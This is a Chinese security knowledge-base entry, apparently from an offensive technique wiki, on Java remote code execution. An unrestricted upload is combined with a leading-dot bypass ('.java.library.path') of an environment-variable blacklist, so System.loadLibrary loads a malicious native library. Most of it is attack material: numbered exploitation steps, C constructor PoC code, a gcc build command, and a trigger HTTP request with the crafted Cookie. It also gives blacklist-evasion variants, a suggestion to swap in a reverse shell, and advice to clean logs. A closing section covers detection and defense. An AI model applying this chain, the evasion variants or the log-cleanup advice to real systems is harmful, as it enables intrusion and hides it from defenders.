---
id: web-java-rce-env-name-blacklist-dot-bypass-java-library-path-loadlibrary
title: Java 库注入：环境变量名黑名单按前缀拦截，前导点 .java.library.path 绕过并把加载路径指向任意上传目录
type: scenario
domain: web
path: web/java/rce
technique: java-library-path-env-blacklist-dot-bypass-loadlibrary
tags:
- java
- rce
- loadlibrary
- jni
- java-library-path
- env
- blacklist-bypass
- file-upload
- native
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1215
  verified_at: '2026-12-14T05:07:14+08:00'
  notes: 已对照原文全文与 10 张图核对：图01 Cookie env=.java.library.path@/var/myapp/data 触发请求；图02 Tomcat 日志回显 uid=501 证明构造函数执行；上传任意扩展名文件到 /var/myapp/data、macOS 需 .dylib、gcc 构造函数编译命令均与原文一致。标题/别名/正文无系列日号与作者包名。affected_versions 未填正确（原文无版本标注）。未执行 PoC。
url: /docs/web/java/rce/web-java-rce-env-name-blacklist-dot-bypass-java-library-path-loadlibrary/
draft: false
kb_aliases:
- Library 注入
- java.library.path 黑名单绕过
- 前导点绕过环境变量黑名单
- System.loadLibrary 加载上传目录
- 环境变量名前缀校验绕过
- 任意 so/dylib 加载执行
---

## 一句话结论

应用允许上传任意扩展名/Content-Type 的文件到已知目录，并从 Cookie 的 `env` 段读取「环境变量名@值」写入运行环境；其黑名单只按前缀拒绝以 `java`、`os`、`file` 开头的变量名，攻击者用前导点 `.java.library.path` 绕过检查，把 `java.library.path` 指向上传目录，随后 `System.loadLibrary("libXXX")` 就会从该目录加载攻击者上传的原生库（`.so`/`.dylib`），库中 `__attribute__((__constructor__))` 函数在加载瞬间执行任意命令。

## 原理

- **两段能力拼成 RCE**：上传功能把任意内容的文件落到固定目录 `/var/myapp/data`（不校验扩展名与类型）；`loadEnv()` 把 Cookie 中 `env` 段的键值写进运行环境/系统属性。两者单独都不致命，但「能写原生库」+「能控制库搜索路径」叠加即为任意代码执行。
- **黑名单的缺陷**：`setEnv()` 只判断变量名是否以 `java`、`os`、`file` 开头。攻击者传入 `.java.library.path`，名字以 `.` 开头，不命中任何前缀；服务端按环境变量名生效的路径设置最终使 `java.library.path` 指向 `/var/myapp/data`（原文未贴出 `setEnv` 源码，机制以原文描述与实测结果为准）。
- **loadLibrary 的搜索语义**：`System.loadLibrary("DEOBFUSCATION_LIB")` 不接收路径，只按 `java.library.path` 依次查找 `libDEOBFUSCATION_LIB.so`（Linux）或 `libDEOBFUSCATION_LIB.dylib`（macOS）并映射执行；路径被改写后，加载的就是攻击者上传的文件。
- **加载即执行**：GCC 的 `__attribute__((__constructor__))` 修饰函数会在共享库加载时（`main` 之前）自动执行；把 `system("id")` 放进构造函数，`loadLibrary` 成功即触发命令，无需调用库内任何方法。
- **平台差异**：macOS 上 `loadLibrary` 只找 `.dylib`，原文把编译好的 `.so` 改名为 `.dylib` 再上传才加载成功；文件名与库名（`lib` 前缀 + 名称 + 后缀）必须匹配。

## 触发条件

- 应用从用户可控输入（Cookie/参数）设置环境变量或系统属性，且只做前缀黑名单；可用前导点、大小写、分隔符等变形绕过。
- 存在可写固定目录的上传功能，扩展名/类型不校验，且该目录可被加载器访问。
- 应用会调用 `System.loadLibrary(name)`，且 `name` 对应的库在攻击者控制的搜索路径中不存在同名合法库（否则优先命中合法库）。
- 原生库架构与 JVM/操作系统匹配（Linux 用 `.so`，macOS 用 `.dylib`）。

## 利用步骤

1. 编写恶意库源码：`__attribute__((__constructor__)) void preload(void){ system("id"); }`。
2. 编译共享库：`gcc -shared -fPIC libDEOBFUSCATION_LIB.c -o libDEOBFUSCATION_LIB.so -ldl`；macOS 目标则产出并命名为 `libDEOBFUSCATION_LIB.dylib`。
3. 通过上传接口把库文件传到 `/var/myapp/data`（任意扩展名/类型均放行）。
4. 发送触发请求：`GET /<应用路径>` 并携带 `Cookie: env=.java.library.path@/var/myapp/data`，令应用把 `java.library.path` 指向上传目录。
5. 应用执行 `System.loadLibrary("DEOBFUSCATION_LIB")` 时从上传目录加载恶意库，构造函数执行命令（原文回显 `uid=501(...) gid=20(staff) ...`）。
6. 可把 `system("id")` 换成反弹 shell/写文件等载荷；清理上传文件与 Cookie 日志。

## PoC

```c
#define _GNU_SOURCE
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

__attribute__ ((__constructor__)) void preload (void){
    system("id");
}
```

```bash
gcc -shared -fPIC libDEOBFUSCATION_LIB.c -o libDEOBFUSCATION_LIB.so -ldl
# macOS 目标：编译后改名为 libDEOBFUSCATION_LIB.dylib 再上传
```

```http
# 上传 libDEOBFUSCATION_LIB.so 到 /var/myapp/data 后，触发环境设置与加载
GET /<应用路径> HTTP/1.1
Host: target:8080
Cookie: env=.java.library.path@/var/myapp/data
```

## 变体与关联

- **其他 loadLibrary 场景**：SecurityManager 只拦 exec、放行 loadLibrary 的沙箱逃逸见 [[web-java-rce-securitymanager-loadlibrary-so-jar-suffix]]；JNI `popen` 完整写法见 [[web-java-rce-custom-jni-native-popen-exec]]；加载瞬间执行可用 `JNI_OnLoad`，见 [[web-java-rce-jni-onload-export-load-time-exec]]。
- **黑名单变形**：除前导点外，可尝试大小写（`JAVA.LIBRARY.PATH`）、尾部点/空格、`java\u0000`、分隔符拼接；若应用把变量名整体转小写并去掉首字符，再评估是否仍能落到 `java.library.path`。
- **变体**：控制 `LD_PRELOAD`/`LD_LIBRARY_PATH`（Linux）或 `DYLD_INSERT_LIBRARIES`（macOS）也可达到同类效果；上传点若做了图片二次渲染，可换用日志/session 文件等可控内容落地原生库。
- **边界**：黑名单若改为白名单或对变量名做规范化/去点校验则失效；`loadLibrary` 名称若固定且系统中已有同名合法库，会优先加载合法库；容器只读文件系统或禁用 JNI 时需另寻路径。

## 检测与防御

- **代码层**：环境变量/系统属性名使用白名单，拒绝任何用户可控的 `java.*`、`os.*`、`file.*` 及变形；不要把请求参数映射到运行环境。
- **配置层**：上传目录不可被加载器搜索（不与 `java.library.path` 重叠），上传做魔数与类型校验，禁止可执行文件落地；以低权限用户运行 JVM，容器只读挂载系统目录。
- **检测**：上传目录出现 ELF/Mach-O 魔数文件；`env`/Cookie 中出现 `java.library.path`、`LD_PRELOAD`、`DYLD_` 等字样；JVM 进程的 `/proc/<pid>/maps` 出现上传目录映射；`loadLibrary` 报错或加载后立即派生子进程。
